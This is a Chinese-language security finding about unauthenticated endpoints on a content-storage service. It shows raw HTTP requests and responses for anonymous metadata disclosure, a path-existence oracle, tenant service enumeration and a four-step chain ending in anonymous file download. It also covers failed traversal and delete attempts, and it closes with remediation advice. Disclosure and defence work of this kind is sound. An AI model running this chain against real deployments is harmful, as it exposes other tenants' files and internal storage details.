## 端点

```
GET https://<cs-host>/v0.1/dentries/actions/get?path=<path>   # 未认证
GET https://<cs-host>/v0.1/dentries/{dentryId}                # 部分 dentry 亦匿名 200，部分 403 CS/REQUIRE_SESSION（不稳定）
GET https://<cs-host>/v0.1/services                          # 未认证租户服务清单（分页/过滤参数无效）
```

## 1. 路径 → dentry 元数据（核心）

请求（除 User-Agent 外不带任何头，无 Cookie / Authorization / token / session）：

```
GET /v0.1/dentries/actions/get?path=/prod_content_uc_gateway/uc-manager/template/模板/组织内成员/11-组织内成员更新导入模板v0.4.xlsx HTTP/1.1
Host: cs.<redacted>
User-Agent: Mozilla/5.0
```

回显（200，约 920B，结构保留、具体标识脱敏）：

```json
{"dentry_id":"c165917d-e1fa-41e1-850c-2af532bc40bd",
 "service_id":"f2a7c994-0431-451a-9d0e-7124d831bb3e",
 "parent_id":"49e377df-f709-4ddd-84b6-990a060fa715",
 "path":"/prod_content_uc_gateway/uc-manager/template/模板/组织内成员/11-组织内成员更新导入模板v0.4.xlsx",
 "type":1,
 "inode_id":"8d039a41-578b-4e6b-bd30-1c899c95a87b",
 "name":"11-组织内成员更新导入模板v0.4.xlsx",
 "scope":1,
 "inode":{"md5":"81c867f1a12f2740617ccc473f481ac8",
          "store":{"bucketName":"sdpcs-<tenant>-prod-rep2","oid":"8d039a41-..."}}}
```

泄露面：目录结构、真实文件名、dentry_id、父目录 id、inode id、文件内容 md5、后端对象存储桶名与 oid。

## 2. 服务名 → 根目录 dentry（枚举链补齐）

```
GET /v0.1/dentries/actions/get?path=/prod_content_uc_gateway
→ 200 {"dentry_id":"24370f37-993a-4b1a-b35a-d10a1f589582","service_id":"f2a7c994-...","parent_id":"0","path":"/prod_content_uc_gateway","type":0}
```

即「服务名（=路径前缀）→ 根目录 dentry → 子路径」三级可逐层走通，type=0 为目录、type=1 为文件。

## 3. 存在性 oracle

```
GET /v0.1/dentries/actions/get?path=/prod_content_uc_gateway/does-not-exist-zzq.txt
→ 400 {"code":"CS/DENTRY_NOT_FOUND","message":"[info='目录项不存在:path=/prod_content_uc_gateway/does-not-exist-zzq.txt']"}
```

200 与 400/CS/DENTRY_NOT_FOUND 二分即可批量判断任意路径是否存在（可据此测绘目录名、猜模板/导出文件名）。

## 4. 匿名租户服务枚举

```
GET /v0.1/services
→ 200 / 7592B
{"items":[{"service_id":"894c3c45-...","developer_uid":424851,"domain":"cs.<redacted>","name":"<svc-a>","info":"..."},
          {"name":"<svc-b>","info":"..."}, ...]}
```

- 一次返回 20 条，字段含 name / service_id / developer_uid / domain / info，可直接当「路径前缀候选表」。
- 实测 `?page=2`、`?offset=20&limit=20`、`?page_size=20`、`?name=` 全部返回同一页 → 分页/过滤参数无效（这也是判断「是不是同一个 sdpcs 实现」的特征）。

## 5. 完整利用链（零真实凭据）

1. `/v0.1/services` 拿服务名 → `/v0.1/dentries/actions/get?path=/<service>` 拿根 dentry。
2. 拼子路径（模板名可从 /v1.1/templates 之类接口或错误信息中猜）→ 拿 dentry_id。
3. 用 uc-gateway `/v1.1/cs_token`（任意自注册 person 账号即可签发 DOWNLOAD_NORMAL_ID，不校验资源归属）签出 token/policy。
4. `GET /v0.1/download?dentryId=…&token=…&policy=…&expireAt=…` 无认证下载，实测取回真实 xlsx（10089B）。
   即「路径/猜测 → dentry → 签名 → 匿名下载」。

## 6. 阴性结论（别浪费轮次）

- `UPLOAD_NORMAL` 的 `path` 中 `../` 不被规范化，serviceName 仍取路径前缀，不能跨服务写入。
- 同路径重复上传不覆盖既有对象，而是在该路径下新建 `<name>_<ts>` 文件（temporary 桶）。
- 删除侧：DELETE_ID 签发只回 date_time；`DELETE /v0.1/dentries/{id}` 只接受 `date=<RFC1123 HTTP-date>`，带 expireAt 会 400 CS/EXPIREAT_ERROR，把 date_time 转 epoch ms 当 expireAt 会 403 CS/TOKEN_EXPIRED。

## 7. 判据汇总

| 观测 | 结论 |
|---|---|
| 匿名 GET path 返回 200 + dentry_id/inode.md5/bucketName | 元数据未认证，成立 |
| 不存在路径 400 CS/DENTRY_NOT_FOUND | 存在性 oracle，成立 |
| 匿名 GET /v0.1/services 返回 items 数组 | 租户服务枚举，成立 |
| path 返回 401/403 CS/REQUIRE_SESSION | 该实例已加认证，改试 `/v0.1/dentries/{id}` 或其它路径前缀 |

## 8. 修复建议

给 `/v0.1/dentries/actions/get` 与 `/v0.1/dentries/{id}` 加认证 + 租户/归属校验；`/v0.1/services` 加认证与租户隔离并修掉匿名增删；响应最小化（去 inode/桶名/oid）；`DENTRY_NOT_FOUND` 与越权响应做成同构以消除 oracle。
